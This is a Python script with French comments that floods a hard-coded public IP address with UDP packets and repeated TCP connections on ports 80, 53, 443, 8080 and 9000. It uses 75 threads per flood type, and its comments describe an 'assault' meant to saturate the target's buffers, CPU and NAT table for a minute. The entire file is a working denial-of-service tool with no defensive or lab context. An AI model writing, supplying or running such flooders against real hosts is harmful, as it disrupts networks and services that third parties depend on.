import socket
import threading
import time
import random

TARGET_IP = "86.243.180.177"
# On cible plusieurs ports critiques : Web(80), DNS(53), et un port aléatoire élevé
PORTS = [80, 53, 443, 8080, 9000] 
PACKET_SIZE = 1400 # Paquets presque à la taille max (MTU) pour charger le CPU
DURATION = 60 # 1 minute d'assaut pur

def udp_flood(port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    data = b"\xFF" * PACKET_SIZE # Rempli de données brutes pour saturer le buffer
    while True:
        try:
            sock.sendto(data, (TARGET_IP, port))
        except:
            break
    sock.close()

def tcp_syn_flood(port):
    while True:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            sock.connect((TARGET_IP, port))
            sock.send(b"\x00")
            sock.close()
        except:
            break

# Lancer beaucoup plus de threads pour saturer la table NAT
print("Début de l'assaut multi-port...")
threads = []

for port in PORTS:
    for _ in range(15): # 15 threads par port = 75 attaques simultanées
        t_udp = threading.Thread(target=udp_flood, args=(port,))
        t_udp.start()
        threads.append(t_udp)
        
        t_tcp = threading.Thread(target=tcp_syn_flood, args=(port,))
        t_tcp.start()
        threads.append(t_tcp)

time.sleep(DURATION)
print("Fin de l'assaut.")
